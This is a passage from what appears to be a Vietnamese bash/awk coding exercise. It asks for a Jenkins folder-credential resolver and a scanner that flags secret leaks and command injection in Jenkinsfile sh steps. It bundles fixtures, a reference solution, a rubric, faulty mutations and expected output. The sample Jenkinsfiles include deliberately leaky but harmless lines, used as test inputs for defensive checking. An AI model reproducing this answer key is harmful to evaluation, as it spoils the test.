== cred_id</code> trên đường tổ tiên của <code>job_path</code>.<br>1) 0 bản ghi &rarr; <code>DENY &lt;job_path&gt; &lt;cred_id&gt; NOT_FOUND</code><br>2) Mọi bản ghi đều có <code>scope == system</code> &rarr; <code>DENY &lt;job_path&gt; &lt;cred_id&gt; SYSTEM_SCOPE</code><br>3) Có nhiều hơn 1 bản ghi <code>global</code> &rarr; <code>WARN &lt;job_path&gt; &lt;cred_id&gt; DUPLICATE_ID</code><br>4) Bản ghi <code>global</code> duy nhất sai <code>kind</code> &rarr; <code>DENY &lt;job_path&gt; &lt;cred_id&gt; WRONG_KIND</code><br>5) Ngược lại &rarr; <code>ALLOW &lt;job_path&gt; &lt;cred_id&gt; &lt;matched_folder&gt;</code></li><li>Sắp xếp toàn bộ dòng output của <code>resolve_creds</code> bằng <code>LC_ALL=C sort</code>.</li></ul></li><li><strong><code>scan_sh_leaks \"$jenkinsfile_text\"</code></strong><ul><li>Đánh số dòng từ 1. Bỏ qua các dòng chú thích có ký tự đầu khác khoảng trắng là <code>//</code>.</li><li>Gom tên biến bí mật khai báo ở các dòng không phải chú thích theo mẫu <code>variable</code>, <code>passwordVariable</code>, hoặc <code>keyFileVariable</code> theo sau là <code>:</code> và <code>'NAME'</code> trong nháy đơn, cho phép khoảng trắng/tab tuỳ ý quanh dấu <code>:</code> (<code>NAME</code> khớp <code>[A-Za-z_][A-Za-z0-9_]*</code>).</li><li>Quét các bước shell nháy kép một dòng có dòng (sau khi cắt khoảng trắng) bắt đầu bằng <code>sh</code>, ít nhất một dấu cách/tab và dấu <code>\"</code> (bỏ qua <code>sh '...'</code>, <code>sh(\"...\")</code> và <code>sh script: \"...\"</code>; dữ liệu đầu vào hợp lệ không dùng dạng ba nháy <code>sh \"\"\"...\"\"\"</code> trên một dòng hay ghép thêm đối số nháy kép khác như <code>label: \"...\"</code> trên cùng dòng). Lấy nội dung từ dấu <code>\"</code> mở đầu đó tới dấu <code>\"</code> cuối cùng trên dòng, bỏ qua các chuỗi đã thoát <code>\\$</code>, rồi tìm mọi nội suy Groovy chưa thoát khớp <code>${...}</code> (nội dung khác rỗng tới <code>}</code>) hoặc <code>$IDENT</code> (<code>[A-Za-z_][A-Za-z0-9_]*</code>).</li><li>Một nội suy chỉ được tính là tham chiếu biến bí mật <code>NAME</code> khi có đúng dạng <code>${NAME}</code>, <code>${env.NAME}</code>, hoặc <code>$NAME</code> (các biểu thức như <code>${X.trim()}</code> hay dạng không ngoặc <code>$env.NAME</code> không tính là tham chiếu bí mật mà tính là nội suy thường). Nếu dòng có ít nhất một tham chiếu biến bí mật, in <code>LINE &lt;lineno&gt; SECRET_LEAK &lt;vars&gt;</code> với <code>&lt;vars&gt;</code> là danh sách tên bí mật duy nhất xếp theo ASCII ngăn bằng dấu <code>,</code>. Ngược lại, nếu có nội suy chưa thoát khác, in <code>LINE &lt;lineno&gt; CMD_INJECTION</code>.</li><li>Nếu tệp không có dòng vi phạm nào, in <code>CLEAN</code>.</li></ul></li></ol>",
   "cho": "set -euo pipefail\n\nSTORE_1=$(cat <<'EOF'\n# Folder credential store\n/              | agent-ssh-key   | ssh               | system\n/              | corp-npm-token  | secret-text       | global\n/team-web      | labflow-reg     | username-password | global\n/team-web/prod | labflow-vps-key | ssh               | global\n/team-web/prod | labflow-env     | secret-file       | global\n/team-mobile   | mobile-sign     | secret-text       | global\nEOF\n)\n\nREQ_1=$(cat <<'EOF'\n# Job credential requests\n/team-web/labflow-pr          | string            | corp-npm-token\n/team-web/labflow-pr          | usernamePassword  | labflow-reg\n/team-web/labflow-pr          | sshUserPrivateKey | labflow-vps-key\n/team-web/prod/labflow-deploy | usernamePassword  | labflow-reg\n/team-web/prod/labflow-deploy | sshUserPrivateKey | labflow-vps-key\n/team-web/prod/labflow-deploy | string            | labflow-env\n/team-mobile/app-build        | usernamePassword  | labflow-reg\n/team-mobile/app-build        | sshUserPrivateKey | agent-ssh-key\n/team-mobile/app-build        | string            | mobile-sign\nEOF\n)\n\nSTORE_2=$(cat <<'EOF'\n  # Duplicate ID across / and /team-web plus trailing slash\n  /          | shared-reg | username-password | global\n  /team-web/ | shared-reg | username-password | global\n  /          | root-only  | secret-text       | global\nEOF\n)\n\nREQ_2=$(cat <<'EOF'\n  /top-job              | string           | root-only\n  /team-web/sub/api-job | usernamePassword | shared-reg\n  /team-web/sub/api-job | string           | missing-id\nEOF\n)\n\nJF_1=$(cat <<'EOF'\npipeline {\n  agent { label 'linux' }\n  stages {\n    stage('Deploy') {\n      steps {\n        withCredentials([\n          string(credentialsId: 'api-tok', variable: 'API_TOKEN'),\n          usernamePassword(credentialsId: 'reg', usernameVariable: 'REG_USR', passwordVariable: 'REG_PSW')\n        ]) {\n          sh \"echo Bearer ${API_TOKEN}\"\n          sh 'echo Bearer \"$API_TOKEN\"'\n          sh \"echo deploying ${params.NOTE}\"\n          sh \"echo literal \\$API_TOKEN and ${env.REG_PSW} ${API_TOKEN}\"\n          // sh \"echo ${API_TOKEN}\"\n          sh \"echo static message\"\n        }\n      }\n    }\n  }\n}\nEOF\n)\n\nJF_2=$(cat <<'EOF'\npipeline {\n  agent { label 'linux' }\n  stages {\n    stage('Safe') {\n      steps {\n        withCredentials([file(credentialsId: 'env-f', variable: 'ENV_FILE')]) {\n          sh 'test -s \"$ENV_FILE\"'\n          sh \"echo literal \\$ENV_FILE\"\n        }\n      }\n    }\n  }\n}\nEOF\n)",
   "viet": "resolve_creds() {\n  # write your solution here\n  :\n}\n\nscan_sh_leaks() {\n  # write your solution here\n  :\n}",
   "chay": "echo \"=== CREDS 1 ===\"\nresolve_creds \"$STORE_1\" \"$REQ_1\"\necho \"=== CREDS 2 ===\"\nresolve_creds \"$STORE_2\" \"$REQ_2\"\necho \"=== SCAN 1 ===\"\nscan_sh_leaks \"$JF_1\"\necho \"=== SCAN 2 ===\"\nscan_sh_leaks \"$JF_2\"",
   "giai": "resolve_creds() {\n  printf '%s\\n===REQ===\\n%s\\n' \"$1\" \"$2\" | LC_ALL=C awk '\n    function trim(s) {\n      sub(/^[ \\t\\r]+/, \"\", s)\n      sub(/[ \\t\\r]+$/, \"\", s)\n      return s\n    }\n    function norm_folder(f) {\n      f = trim(f)\n      if (length(f) > 1 && substr(f, length(f), 1) == \"/\") {\n        f = substr(f, 1, length(f) - 1)\n      }\n      return f\n    }\n    function parent_folder(p,    i, last) {\n      last = 0\n      for (i = 1; i <= length(p); i++) {\n        if (substr(p, i, 1) == \"/\") last = i\n      }\n      if (last <= 1) return \"/\"\n      return substr(p, 1, last - 1)\n    }\n    function is_ancestor(folder, job,    cur) {\n      cur = parent_folder(job)\n      while (1) {\n        if (cur == folder) return 1\n        if (cur == \"/\") return 0\n        cur = parent_folder(cur)\n      }\n    }\n    BEGIN {\n      mode = \"store\"\n      scnt = 0\n      expected[\"string\"] = \"secret-text\"\n      expected[\"usernamePassword\"] = \"username-password\"\n      expected[\"file\"] = \"secret-file\"\n      expected[\"sshUserPrivateKey\"] = \"ssh\"\n    }\n    $0 == \"===REQ===\" {\n      mode = \"req\"\n      next\n    }\n    {\n      line = trim($0)\n      if (line == \"\" || substr(line, 1, 1) == \"#\") next\n      split(line, f, \"|\")\n      if (mode == \"store\") {\n        scnt++\n        sfolder[scnt] = norm_folder(f[1])\n        sid[scnt] = trim(f[2])\n        skind[scnt] = trim(f[3])\n        sscope[scnt] = trim(f[4])\n      } else {\n        job = trim(f[1])\n        bnd = trim(f[2])\n        cid = trim(f[3])\n        any_m = 0\n        glob_m = 0\n        last_idx = 0\n        for (i = 1; i <= scnt; i++) {\n          if (sid[i] == cid && is_ancestor(sfolder[i], job)) {\n            any_m++\n            if (sscope[i] == \"global\") {\n              glob_m++\n              last_idx = i\n            }\n          }\n        }\n        if (any_m == 0) {\n          printf \"DENY %s %s NOT_FOUND\\n\", job, cid\n        } else if (glob_m == 0) {\n          printf \"DENY %s %s SYSTEM_SCOPE\\n\", job, cid\n        } else if (glob_m > 1) {\n          printf \"WARN %s %s DUPLICATE_ID\\n\", job, cid\n        } else if (skind[last_idx] != expected[bnd]) {\n          printf \"DENY %s %s WRONG_KIND\\n\", job, cid\n        } else {\n          printf \"ALLOW %s %s %s\\n\", job, cid, sfolder[last_idx]\n        }\n      }\n    }\n  ' | LC_ALL=C sort\n}\n\nscan_sh_leaks() {\n  printf '%s\\n' \"$1\" | LC_ALL=C awk '\n    function trim(s) {\n      sub(/^[ \\t\\r]+/, \"\", s)\n      sub(/[ \\t\\r]+$/, \"\", s)\n      return s\n    }\n    {\n      lines[NR] = $0\n      t = trim($0)\n      if (substr(t, 1, 2) == \"//\") next\n      rest = $0\n      while (match(rest, /(variable|passwordVariable|keyFileVariable)[ \\t]*:[ \\t]*\\047[A-Za-z_][A-Za-z0-9_]*\\047/)) {\n        seg = substr(rest, RSTART, RLENGTH)\n        q1 = index(seg, \"\\047\")\n        vname = substr(seg, q1 + 1, length(seg) - q1 - 1)\n        secrets[vname] = 1\n        rest = substr(rest, RSTART + RLENGTH)\n      }\n    }\n    END {\n      found = 0\n      for (ln = 1; ln <= NR; ln++) {\n        raw = lines[ln]\n        t = trim(raw)\n        if (substr(t, 1, 2) == \"//\") continue\n        if (!match(t, /^sh[ \\t]+\"/)) continue\n        body = substr(t, RSTART + RLENGTH)\n        sub(/\"[^\"]*$/, \"\", body)\n        gsub(/\\\\\\$/, \"\", body)\n        has_interp = 0\n        for (k in hit) delete hit[k]\n        rest = body\n        while (match(rest, /\\$\\{[^}]+\\}|\\$[A-Za-z_][A-Za-z0-9_]*/)) {\n          tok = substr(rest, RSTART, RLENGTH)\n          has_interp = 1\n          if (substr(tok, 1, 2) == \"${\") {\n            inner = substr(tok, 3, length(tok) - 3)\n            if (substr(inner, 1, 4) == \"env.\") {\n              cand = substr(inner, 5)\n              if (cand in secrets) hit[cand] = 1\n            } else if (inner in secrets) {\n              hit[inner] = 1\n            }\n          } else {\n            cand = substr(tok, 2)\n            if (cand in secrets) hit[cand] = 1\n          }\n          rest = substr(rest, RSTART + RLENGTH)\n        }\n        if (has_interp) {\n          cnt = 0\n          for (k in hit) {\n            cnt++\n            arr[cnt] = k\n          }\n          if (cnt > 0) {\n            for (a = 1; a <= cnt; a++) {\n              for (b = a + 1; b <= cnt; b++) {\n                if (arr[b] < arr[a]) {\n                  tmp = arr[a]; arr[a] = arr[b]; arr[b] = tmp\n                }\n              }\n            }\n            joined = arr[1]\n            for (a = 2; a <= cnt; a++) joined = joined \",\" arr[a]\n            printf \"LINE %d SECRET_LEAK %s\\n\", ln, joined\n          } else {\n            printf \"LINE %d CMD_INJECTION\\n\", ln\n          }\n          found++\n        }\n      }\n      if (found == 0) print \"CLEAN\"\n    }\n  '\n}",
   "rubric": [
    [
     "ancestors",
     "Resolves credentials strictly along ancestor folders up to / (excluding siblings and children) and normalizes trailing slashes",
     "Tra cứu credential đúng theo chuỗi folder tổ tiên lên tới / (không nhìn anh em hay con) và chuẩn hoá dấu / cuối",
     1
    ],
    [
     "scope_kind",
     "Enforces SYSTEM_SCOPE, DUPLICATE_ID, WRONG_KIND, NOT_FOUND priority and sorts output with LC_ALL=C sort",
     "Áp đúng thứ tự ưu tiên SYSTEM_SCOPE, DUPLICATE_ID, WRONG_KIND, NOT_FOUND và sắp xếp bằng LC_ALL=C sort",
     1
    ],
    [
     "secret_vars",
     "Extracts bound secret variable names and ignores comment lines and single-quoted sh steps",
     "Trích đúng tên biến bí mật từ binding, bỏ qua dòng chú thích và bước sh nháy đơn",
     1
    ],
    [
     "interp_scan",
     "Distinguishes SECRET_LEAK (sorted unique vars) vs CMD_INJECTION, ignores escaped \\$, and prints CLEAN when safe",
     "Phân biệt đúng SECRET_LEAK (biến duy nhất xếp ASCII) với CMD_INJECTION, bỏ qua \\$ đã thoát và in CLEAN khi sạch",
     1
    ]
   ],
   "sai": [
    [
     "ignore_folder_hierarchy",
     "if (sid[i] == cid && is_ancestor(sfolder[i], job))",
     "if (sid[i] == cid)"
    ],
    [
     "allow_system_scope",
     "if (sscope[i] == \"global\")",
     "if (sscope[i] == \"global\" || sscope[i] == \"system\")"
    ],
    [
     "ignore_duplicate_id",
     "else if (glob_m > 1)",
     "else if (glob_m > 99)"
    ],
    [
     "flag_escaped_dollar",
     "gsub(/\\\\\\$/, \"\", body)",
     "gsub(/NEVERMATCH/, \"\", body)"
    ],
    [
     "flag_single_quoted_sh",
     "if (!match(t, /^sh[ \\t]+\"/)) continue",
     "if (!match(t, /^sh[ \\t]+[\"\\047]/)) continue"
    ]
   ],
   "dung": [
    [
     "sub_based_parent_folder",
     "function parent_folder(p,    i, last) {\n      last = 0\n      for (i = 1; i <= length(p); i++) {\n        if (substr(p, i, 1) == \"/\") last = i\n      }\n      if (last <= 1) return \"/\"\n      return substr(p, 1, last - 1)\n    }",
     "function parent_folder(p) {\n      sub(/\\/[^\\/]*$/, \"\", p)\n      return p == \"\" ? \"/\" : p\n    }"
    ]
   ],
   "ket_qua": "=== CREDS 1 ===\nALLOW /team-mobile/app-build mobile-sign /team-mobile\nALLOW /team-web/labflow-pr corp-npm-token /\nALLOW /team-web/labflow-pr labflow-reg /team-web\nALLOW /team-web/prod/labflow-deploy labflow-reg /team-web\nALLOW /team-web/prod/labflow-deploy labflow-vps-key /team-web/prod\nDENY /team-mobile/app-build agent-ssh-key SYSTEM_SCOPE\nDENY /team-mobile/app-build labflow-reg NOT_FOUND\nDENY /team-web/labflow-pr labflow-vps-key NOT_FOUND\nDENY /team-web/prod/labflow-deploy labflow-env WRONG_KIND\n=== CREDS 2 ===\nALLOW /top-job root-only /\nDENY /team-web/sub/api-job missing-id NOT_FOUND\nWARN /team-web/sub/api-job shared-reg DUPLICATE_ID\n=== SCAN 1 ===\nLINE 10 SECRET_LEAK API_TOKEN\nLINE 12 CMD_INJECTION\nLINE 13 SECRET_LEAK API_TOKEN,REG_PSW\n=== SCAN 2 ===\nCLEAN"
  }
 ]
});
